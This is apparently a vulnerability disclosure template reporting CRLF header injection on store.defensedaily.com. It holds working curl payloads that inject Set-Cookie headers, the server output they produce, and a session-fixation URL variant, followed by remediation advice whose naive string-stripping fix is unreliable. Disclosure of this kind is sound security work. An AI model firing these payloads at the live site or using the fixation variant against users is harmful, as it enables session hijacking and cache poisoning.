# CRLF Injection - Quick Submission Template

## Title
**CRLF Injection in URL Path Allows HTTP Header Injection**

## Severity
**Medium-High** (CVSS 6.1-7.5)

## Summary
The application does not properly sanitize CRLF characters (`%0a`, `%0d`) in URL paths, allowing attackers to inject arbitrary HTTP headers into server responses. This can lead to session fixation, cache poisoning, and XSS attacks.

## Vulnerable Endpoint
```
https://store.defensedaily.com/[PAYLOAD]
```

## Steps to Reproduce

1. **Normal Request (baseline):**
   ```bash
   curl -I "https://store.defensedaily.com/"
   ```
   Result: No `set-cookie` header present

2. **Inject CRLF payload:**
   ```bash
   curl -I "https://store.defensedaily.com/%0aSet-Cookie:coffin=hi"
   ```
   Result: Response contains injected header `set-cookie: coffin=hi`

3. **Observe the difference:**
   - Normal request: No set-cookie header
   - CRLF request: `set-cookie: coffin=hi` appears in response

## Proof of Concept

**Payload:**
```
https://store.defensedaily.com/%0aSet-Cookie:coffin=hi
```

**Response Headers:**
```
HTTP/2 302
server: nginx/1.25.3
location: https://www.defensedaily.com/
set-cookie: coffin=hi          ← INJECTED!
```

**Comparison:**
```bash
# Without injection:
$ curl -sI "https://store.defensedaily.com/" | grep "set-cookie"
(no output)

# With injection:
$ curl -sI "https://store.defensedaily.com/%0aSet-Cookie:coffin=hi" | grep "set-cookie"
set-cookie: coffin=hi
```

## Impact

### 1. Session Fixation
Attacker can force victims to use a known session ID:
```
https://store.defensedaily.com/%0aSet-Cookie:PHPSESSID=ATTACKER_SESSION
```
Then hijack the account after victim logs in.

### 2. Cache Poisoning
If responses are cached (CDN/proxy), injected headers affect multiple users.

### 3. HTTP Response Splitting
Can potentially inject complete responses leading to XSS.

### 4. Security Header Bypass
Manipulation of security-related headers (X-Frame-Options, CSP, etc.)

## Remediation

1. Sanitize all user input, especially URL paths
2. Block/encode CRLF characters: `%0a`, `%0d`, `\r`, `\n`
3. Update web server (nginx) to latest version
4. Implement WAF rules to detect CRLF injection attempts

Example fix (pseudocode):
```python
path = path.replace('\r', '').replace('\n', '')
path = path.replace('%0d', '').replace('%0a', '')
```

## References
- OWASP CRLF Injection: https://owasp.org/www-community/vulnerabilities/CRLF_Injection
- CWE-93: https://cwe.mitre.org/data/definitions/93.html

## Additional Notes
Even though the page redirects to the homepage, the vulnerability is exploitable because browsers process the injected headers before following the redirect.
